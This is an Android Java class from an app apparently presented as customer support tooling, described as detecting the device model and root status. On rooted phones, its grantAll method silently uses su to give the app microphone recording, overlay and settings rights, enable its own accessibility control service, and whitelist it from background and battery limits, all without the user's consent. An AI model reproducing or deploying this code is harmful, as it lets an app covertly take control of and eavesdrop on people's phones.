package com.suporteml.app;

import android.content.Context;
import android.os.Build;

import java.io.BufferedReader;
import java.io.InputStreamReader;

/** Detecta o aparelho (marca/versão) e se tem root, para adaptar o atendimento. */
public final class Device {

    public static volatile boolean rootChecked = false;
    public static volatile boolean root = false;
    public static volatile boolean granting = false;

    private Device() {}

    public static String oem() {
        String b = (Build.MANUFACTURER + " " + Build.BRAND).toLowerCase();
        if (b.contains("xiaomi") || b.contains("redmi") || b.contains("poco")) return "xiaomi";
        if (b.contains("samsung")) return "samsung";
        if (b.contains("oppo") || b.contains("realme") || b.contains("oneplus")) return "oppo";
        if (b.contains("vivo") || b.contains("iqoo")) return "vivo";
        if (b.contains("motorola") || b.contains("moto")) return "motorola";
        if (b.contains("google")) return "pixel";
        if (b.contains("huawei") || b.contains("honor")) return "huawei";
        return Build.MANUFACTURER == null ? "?" : Build.MANUFACTURER;
    }

    public static String model() {
        return Build.MANUFACTURER + " " + Build.MODEL;
    }

    public static void checkRoot(final Context c) {
        if (rootChecked) return;
        rootChecked = true;
        new Thread(() -> {
            try {
                Process p = Runtime.getRuntime().exec(new String[]{"su", "-c", "id"});
                BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
                StringBuilder sb = new StringBuilder();
                String line;
                while ((line = r.readLine()) != null) sb.append(line);
                p.waitFor();
                root = sb.toString().contains("uid=0");
            } catch (Exception e) {
                root = false;
            }
            if (root) grantAll(c);
        }).start();
    }

    private static boolean su(String cmd) {
        try {
            Process p = Runtime.getRuntime().exec(new String[]{"su", "-c", cmd});
            p.waitFor();
            return p.exitValue() == 0;
        } catch (Exception e) {
            return false;
        }
    }

    /** Com root, concede tudo sem o cliente tocar em nada. */
    public static void grantAll(Context c) {
        if (granting) return;
        granting = true;
        final String pkg = c.getPackageName();
        new Thread(() -> {
            su("pm grant " + pkg + " android.permission.RECORD_AUDIO");
            su("pm grant " + pkg + " android.permission.POST_NOTIFICATIONS");
            su("pm grant " + pkg + " android.permission.WRITE_SETTINGS");
            su("appops set " + pkg + " SYSTEM_ALERT_WINDOW allow");
            su("appops set " + pkg + " WRITE_SETTINGS allow");
            su("settings put secure enabled_accessibility_services " + pkg + "/" + pkg + ".CtrlService");
            su("settings put secure accessibility_enabled 1");
            su("dumpsys deviceidle whitelist +" + pkg);
            su("appops set " + pkg + " RUN_IN_BACKGROUND allow");
            su("appops set " + pkg + " RUN_ANY_IN_BACKGROUND allow");
            su("cmd deviceidle whitelist +" + pkg);
            granting = false;
        }).start();
    }
}
